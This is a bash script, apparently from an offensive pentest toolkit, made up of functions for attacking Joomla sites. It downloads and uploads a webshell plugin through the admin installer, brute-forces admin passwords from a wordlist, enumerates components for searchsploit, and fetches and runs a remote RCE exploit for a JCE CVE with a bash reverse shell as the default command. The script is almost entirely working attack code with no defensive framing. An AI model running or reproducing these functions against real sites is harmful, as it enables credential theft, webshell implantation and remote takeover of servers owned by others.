#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")


create_joomla_extension() {
    local url="https://github.com/p0dalirius/Joomla-webshell-plugin/archive/refs/heads/master.zip"
    local extension_dir="joomla_webshell"
    if [[ ! -d "$extension_dir" ]]; then
        wget "$url" -O "$extension_dir.zip" >> $trail_log
        unzip "$extension_dir.zip" -d .
        mv Joomla-webshell-plugin-master "$extension_dir"
        rm "$extension_dir.zip"
    fi
    pushd "$extension_dir" || return 1
    make
    popd || return 1    
    
}

login_joomla() {
    if ! run_joomla_default; then
        return 1
    fi
    if [[ -z $username ]]; then
        echo "username is not set"
        return 1
    fi
    if [[ -z $password ]]; then
        echo "password is not set"
        return 1
    fi
    target_url="$target_joomla/administrator/index.php"
    cookie_jar="joomla_cookies.txt"
    if [[ -f $cookie_jar ]]; then
        rm $cookie_jar
    fi
    local hidden_inputs=$(get_post_hidden_inputs "$target_url")
    local post_data="username=$username&passwd=$password&$hidden_inputs"
    if [[ -z $use_proxy ]] || [[ $use_proxy == "false" ]]; then
        proxy_option=""
    else
        proxy_option="--proxy localhost:8080"
    fi
    response=$(curl -L -b $cookie_jar -c $cookie_jar -s -d "$post_data" "$target_url" $proxy_option)
    if [[ -z $response ]]; then
        echo "No response from server."
        return 1
    fi
    if [[ $response == *"Username and password do not match"* ]]; then  
        echo "Login failed for $username:$password"
        return 1
    else
        echo "Login successful for $username:$password"
        return 0
    fi

}

upload_joomla_extension() {
    if ! run_joomla_default; then
        return 1
    fi
    target_url="$target_joomla/administrator/index.php?option=com_installer&view=install"
    local hidden_inputs=$(get_iis_hidden_inputs "$target_url")
    if [[ -z $hidden_inputs ]]; then
        echo "Could not retrieve hidden inputs for Joomla extension upload."
        return 1
    else
        echo $hidden_inputs
    fi
    webshell_location="joomla_webshell/dist/joomla-webshell-plugin-1.1.0.zip"
    if [[ -f $webshell_location ]]; then
        echo "Uploading Joomla extension..."
        other_form_data="-F install_directory=/var/www/html/joomla/tmp -F install_url= -F installtype=upload"
        response=$(curl -L -b $cookie_jar -c $cookie_jar -s -F "install_package=@$webshell_location;type=application/zip" $hidden_inputs $other_form_data "$target_url" $proxy_option)
        if [[ $response == *"Installation of the module was successful"* ]]; then
            echo "Joomla extension uploaded successfully."
            return 0
        else
            echo "Failed to upload Joomla extension."
            return 1
        fi
    else
        echo "Joomla extension file not found."
        return 1
    fi

}

joomla_brute() {
    if ! run_joomla_default; then
        return 1
    fi
    target_url="$target_joomla/administrator/index.php"
    local hidden_inputs=""
    if [[ -z $username ]]; then
        username="admin"
    fi
    if [[ -z $password_file ]]; then
        password_file="passwords.txt"
    fi
    if [[ ! -f $password_file ]]; then
        echo "Password file not found: $password_file"
        return 1
    fi
    cookie_jar="joomla_cookies.txt"
    echo "Starting Joomla brute-force attack with username: $username and password file: $password_file"
    while read -r password; do
        hidden_inputs=$(get_post_hidden_inputs "$target_url")
        post_data="username=$username&passwd=$password&$hidden_inputs"
        #echo $target_url
        local response=$(curl -L -b $cookie_jar -c $cookie_jar -s -d "$post_data" "$target_url" $proxy_option)
        if [[ -z $response ]]; then
            echo "No response from server."
            echo "Last tried username: $username Password: $password"
            return 1
        fi
        if [[ $response == *"Username and password do not match"* ]]; then
            continue
        else
            echo "$response"
            echo "Successful login! Username: $username Password: $password"
            return 0
        fi
    done < "$password_file"
    echo "Brute-force attack failed."
    return 1    
}

run_joomla_default() {
    if [[ -z $target_joomla ]]; then
        echo "target_joomla is not set"
        return 1
    fi
    target_joomla=${target_joomla%/}
    if [[ $target_joomla != http* ]]; then
        target_joomla="http://$target_joomla"
    fi
}

searchsploit_joomla() {
    if ! run_joomla_default; then
        return 1
    fi
    local url="$target_joomla/administrator/components/"
    response=$(curl -s "$url" $proxy_option)
    components=$(echo "$response" | grep com | grep -oP 'href="\K[^"/]+' )
    local log_file="$log_dir/joomla_exploits.log"
    if [[ -f $log_file ]]; then
        echo "Logfile exists"
        return 0
    fi
    for component in $components; do
        echo "Searching exploits for component: $component"
        local component_name=${component#com_}
        echo "Component name: $component_name"
        response=$(curl -s "${url}${component}/$component_name.xml" $proxy_option)
        if [[ -z $response ]]; then
            echo "Failed to fetch component XML for $component_name"
            continue
        fi
        version=$(echo "$response" | grep -oP '<version>\K[^<]+')
        echo "Component $component_name version: $version"
        searchsploit "Joomla $component_name" | tee -a "$log_file"
    done
    echo "Search completed. Results saved to $log_file"
}

get_joomla_version() {
    if [[ -z $target_joomla ]]; then
        echo "target_joomla is not set"
        return 1
    fi
    target_joomla=${target_joomla%/}
    local url="$target_joomla/administrator/manifests/files/joomla.xml"
    response=$(curl -s "$url" $proxy_option)
    if [[ -z $response ]]; then
        echo "Failed to fetch Joomla XML"
        return 1
    fi
    version=$(echo "$response" | grep -oP '<version>\K[^<]+')
    echo "Joomla version: $version"
}

run_joomscan() {
    if [[ -z $target_joomla ]]; then
        echo "target_joomla is not set"
        return 1
    fi
    target_joomla=${target_joomla%/}
    local url="$target_joomla"
    local log_file="$log_dir/joomscan_$(echo "$url" | sed 's/[^a-zA-Z0-9]/_/g').log"
    if [[ -f $log_file ]]; then
        echo "Logfile exists"
        return 0
    fi
    echo "Running joomscan for $url"
    joomscan -ec -u "$url" | tee -a "$log_file"
}


perform_cve_2026_48907() {
    local url="https://raw.githubusercontent.com/aramosf/joomla_exploits/refs/heads/main/real-impact/CVE-2026-48907/exploits/cve_2026_48907_jce_real_http_rce.py"
    local cve_dir="CVE-2026-48907"
    if [[ ! -d "$cve_dir" ]]; then
        mkdir -p "$cve_dir"
        wget "$url" -P "$cve_dir"
    fi
    if [[ -z "$target_url" ]]; then
        echo "target_url is not set"
        return 1
    fi
    if [[ -z "$cmd" ]]; then
        cmd=$(get_bash_reverse_shell)
    fi
    pushd "$cve_dir"
    if [[ -z $check_jce_version ]] || [[ $check_jce_version == "true" ]]; then
        response=$(curl -s "${target_url%/}/administrator/components/com_jce/jce.xml")
        if [[ -z "$response" ]]; then
            echo "Failed to get response from $target_url"
            return 1
        fi
        jce_version=$(echo "$response" | grep -oP '(?<=<version>)\K.*?(?=</version>)')
        if [[ -z "$jce_version" ]]; then
            echo "JCE version not found in response"
            return 1
        fi
        echo "JCE version: $jce_version"
        if ! is_version_vulnerable "$jce_version" "2.9.99.5"; then
            echo "JCE version is not vulnerable"
            return 1
        fi
    fi
    python cve_2026_48907_jce_real_http_rce.py --url "$target_url" --cmd "$cmd" --output "$log_dir/$cve_dir_${target_url//[:\/]/_}.log"
    popd

}
